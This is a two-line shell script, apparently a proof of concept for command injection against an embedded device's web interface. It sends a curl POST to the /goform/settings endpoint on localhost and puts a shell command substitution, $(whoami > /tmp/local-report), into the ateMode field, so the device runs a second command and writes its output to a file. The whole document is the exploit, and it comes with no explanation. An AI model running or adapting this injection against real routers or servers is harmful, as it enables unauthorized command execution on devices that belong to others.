#!/bin/sh
curl 'http://127.0.0.1/goform/settings' --data "ateMode=$(whoami > /tmp/local-report)"
